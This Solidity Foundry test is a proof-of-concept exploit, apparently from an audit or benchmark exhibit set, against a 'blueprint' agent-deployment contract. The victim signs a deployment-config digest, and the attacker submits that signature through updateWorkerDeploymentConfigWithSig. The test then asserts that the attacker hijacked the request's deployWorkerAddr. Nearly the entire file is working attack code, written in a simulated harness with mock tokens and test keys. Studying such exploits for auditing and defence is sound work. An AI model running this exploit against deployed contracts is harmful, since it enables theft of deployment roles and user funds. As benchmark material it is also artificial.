// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_9003_L08_r3 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createVictimRequest(address victim, bytes32 pid) private returns (bytes32 req) {
        vm.prank(victim);
        req = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();

        bytes32 pid = keccak256("project-l08");
        bytes32 req = _createVictimRequest(victim, pid);

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, req);

        string memory cfg = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, cfg, sig);

        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(req);
        assertEq(deployWorkerAddr, attacker, "attacker did not hijack deployWorkerAddr");
    }
}
